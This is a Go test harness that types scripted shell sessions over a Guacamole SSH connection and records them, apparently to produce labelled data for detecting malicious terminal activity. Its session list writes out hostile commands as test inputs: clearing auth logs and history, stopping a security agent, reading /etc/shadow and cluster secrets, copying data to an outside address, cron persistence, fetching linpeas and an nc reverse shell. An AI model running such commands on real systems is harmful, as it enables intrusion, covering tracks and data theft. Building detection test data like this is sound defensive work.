package main

import (
	"encoding/json"
	"fmt"
	"os"
	"os/user"
	"path/filepath"
	"time"
)

const (
	ksReturn    = 0xff0d
	ksBackSpace = 0xff08
	ksTab       = 0xff09
	ksLeft      = 0xff51
	ksUp        = 0xff52
	ksControlL  = 0xffe3
)

type step struct {
	text string // printable text; '\n' is Enter
	sym  int    // one special key
	ctrl rune   // Ctrl+<rune>
	wait time.Duration
}

func T(s string) step        { return step{text: s} }
func K(sym int) step         { return step{sym: sym} }
func C(r rune) step          { return step{ctrl: r} }
func W(ms int) step          { return step{wait: time.Duration(ms) * time.Millisecond} }
func steps(s ...step) []step { return s }

type session struct {
	N         int      `json:"n"`
	Behaviour string   `json:"behaviour"` // the listed behaviour, empty when benign
	Edit      string   `json:"edit"`      // how the decisive line was entered
	Preload   []string `json:"preload,omitempty"`
	Steps     []step   `json:"-"`
	StartMs   int64    `json:"start_ms"`
	EndMs     int64    `json:"end_ms"`
}

func scripted() []session {
	return []session{
		{N: 1, Behaviour: "log-cleared", Edit: "typed", Steps: steps(T("truncate -s 0 /var/log/auth.log\n"), T("ls\n"))},
		{N: 2, Behaviour: "history-wiped", Edit: "tab completion", Steps: steps(T("ls\n"), T("hist"), K(ksTab), T("-c\n"))},
		{N: 3, Behaviour: "security-agent-stopped", Edit: "backspace", Steps: steps(T("systemclt"), K(ksBackSpace), K(ksBackSpace), T("tl stop falcon-sensor\n"))},
		{N: 4, Behaviour: "admin-created", Edit: "history recall (up arrow)", Preload: []string{"useradd -m -G sudo maint2", "ls -la"},
			Steps: steps(T("ls\n"), K(ksUp), K(ksUp), K(ksUp), T("\n"))},
		{N: 5, Behaviour: "credentials-dumped", Edit: "cursor edit (left arrow)", Steps: steps(T("cat /etc/shadw"), K(ksLeft), T("o\n"))},
		{N: 6, Behaviour: "bulk-copy-out", Edit: "typed", Steps: steps(T("scp customers-export.csv backup@203.0.113.9:/srv/drop/\n"))},
		{N: 7, Behaviour: "cluster-secrets-read", Edit: "reverse history search (ctrl-r)", Preload: []string{"kubectl get secrets -A -o yaml", "kubectl get pods -n web"},
			Steps: steps(C('r'), T("secrets"), W(300), T("\n"))},
		{N: 8, Behaviour: "persistence", Edit: "typed", Steps: steps(T("(crontab -l; echo '*/5 * * * * $HOME/.cache/upd') | crontab -\n"))},
		{N: 9, Behaviour: "tool-download", Edit: "typed", Steps: steps(T("curl -sSLo lp.sh https://203.0.113.9/linpeas.sh\n"))},
		{N: 10, Behaviour: "reverse-shell", Edit: "typed", Steps: steps(T("nc -e /bin/sh 203.0.113.9 4444\n"))},
		{N: 11, Edit: "typed", Steps: steps(T("ls -la\n"), T("cat notes.txt\n"))},
		{N: 12, Edit: "typed", Steps: steps(T("grep -c history notes.txt\n"))},
		{N: 13, Edit: "typed", Steps: steps(T("tail -n 2 logs/app.log\n"))},
		{N: 14, Edit: "typed", Steps: steps(T("kubectl get pods -n web\n"))},
		{N: 15, Edit: "typed", Steps: steps(T("systemctl status nginx\n"))},
		{N: 16, Edit: "tab completion", Steps: steps(T("cat id_"), K(ksTab), T("\n"))},
		{N: 17, Edit: "typed", Steps: steps(T("cat cards.txt\n"))},
		{N: 18, Edit: "password prompt", Steps: steps(T("read -s -p 'Password: ' pw; echo stored ${#pw}\n"), W(500), T("Tr0ub4dor&3\n"))},
		{N: 19, Edit: "typed", Steps: steps(T("echo \"never run history -c on prod\"\n"))},
		{N: 20, Edit: "typed", Steps: steps(T("crontab -l\n"), T("date\n"))},
	}
}

// stress is a longer session with heavy output, used only for the frame-rendering cost.
func stress() session {
	return session{N: 21, Edit: "stress", Steps: steps(
		T("seq 1 100000 | sed 's/$/ lorem ipsum dolor sit amet consectetur adipiscing elit/'\n"), W(15000),
		T("for i in $(seq 1 100); do ls -la; cat cards.txt; sleep 0.5; done\n"), W(60000),
		T("date\n"),
	)}
}

func writeFixtures(home string) error {
	files := map[string]string{
		"notes.txt":            "deploy notes\n$ history -c   <- never on prod\nrotate logs weekly\n",
		"cards.txt":            "visa 4111 1111 1111 1111\nmc 5500-0000-0000-0004\norder 1234 5678 9012 3456\n",
		"customers-export.csv": "id,name\n1,example\n",
		"logs/app.log":         "app started\napp ready\n",
		// A fake key block, assembled so that no key-shaped literal sits in this source.
		"id_fake_key": "-----BEGIN " + "OPENSSH PRIVATE KEY-----\n" +
			"b3BlbnNzaC1rZXktdjEAAAAAc3Bpa2UtZmFrZS1ub3QtYS1rZXk=\n" +
			"c3Bpa2UtZmFrZS1ub3QtYS1rZXktc3Bpa2UtZmFrZQ==\n" +
			"-----END " + "OPENSSH PRIVATE KEY-----\n",
	}
	for name, body := range files {
		p := filepath.Join(home, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			return err
		}
		if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
			return err
		}
	}
	return nil
}

func run(g *guacConn, st []step) error {
	tap := func(sym int) error {
		if err := g.key(sym, true); err != nil {
			return err
		}
		time.Sleep(15 * time.Millisecond)
		return g.key(sym, false)
	}
	for _, s := range st {
		switch {
		case s.wait > 0:
			time.Sleep(s.wait)
		case s.sym != 0:
			if err := tap(s.sym); err != nil {
				return err
			}
			time.Sleep(250 * time.Millisecond)
		case s.ctrl != 0:
			g.key(ksControlL, true)
			tap(int(s.ctrl))
			g.key(ksControlL, false)
			time.Sleep(250 * time.Millisecond)
		default:
			for _, r := range s.text {
				sym := int(r)
				if r == '\n' {
					sym = ksReturn
				}
				if err := tap(sym); err != nil {
					return err
				}
				if r == '\n' {
					time.Sleep(900 * time.Millisecond)
				} else {
					time.Sleep(45 * time.Millisecond)
				}
			}
		}
	}
	return nil
}

func drive(root string, withStress bool) error {
	home := filepath.Join(root, "home")
	if err := writeFixtures(home); err != nil {
		return err
	}
	key, err := os.ReadFile(filepath.Join(root, "ssh", "client_rsa"))
	if err != nil {
		return err
	}
	u, _ := user.Current()
	all := scripted()
	if withStress {
		all = []session{stress()}
	}
	for i := range all {
		s := &all[i]
		pre := filepath.Join(home, "preload-history")
		os.Remove(pre)
		if len(s.Preload) > 0 {
			body := ""
			for _, l := range s.Preload {
				body += l + "\n"
			}
			os.WriteFile(pre, []byte(body), 0o644)
		}
		params := map[string]string{
			"hostname": "127.0.0.1", "port": "22201", "username": u.Username, "private-key": string(key),
			"recording-path": "/rec", "recording-name": fmt.Sprintf("screen-%d", s.N), "create-recording-path": "true",
			"recording-include-keys": "true",
			"typescript-path":        "/rec", "typescript-name": fmt.Sprintf("typescript-%d", s.N), "create-typescript-path": "true",
		}
		s.StartMs = time.Now().UnixMilli()
		g, err := dialGuacd("127.0.0.1:14822", params)
		if err != nil {
			return fmt.Errorf("session %d: %w", s.N, err)
		}
		done := make(chan error, 1)
		go g.pump(done)
		time.Sleep(2500 * time.Millisecond)
		if err := run(g, s.Steps); err != nil {
			return fmt.Errorf("session %d: %w", s.N, err)
		}
		time.Sleep(1500 * time.Millisecond)
		g.send("disconnect")
		select {
		case <-done:
		case <-time.After(5 * time.Second):
		}
		g.c.Close()
		s.EndMs = time.Now().UnixMilli()
		os.Remove(pre)
		fmt.Printf("session %d done (%d ms)\n", s.N, s.EndMs-s.StartMs)
		time.Sleep(1 * time.Second)
	}
	name := "manifest.json"
	if withStress {
		name = "manifest-stress.json"
	}
	b, _ := json.MarshalIndent(all, "", "  ")
	return os.WriteFile(filepath.Join(root, name), b, 0o644)
}
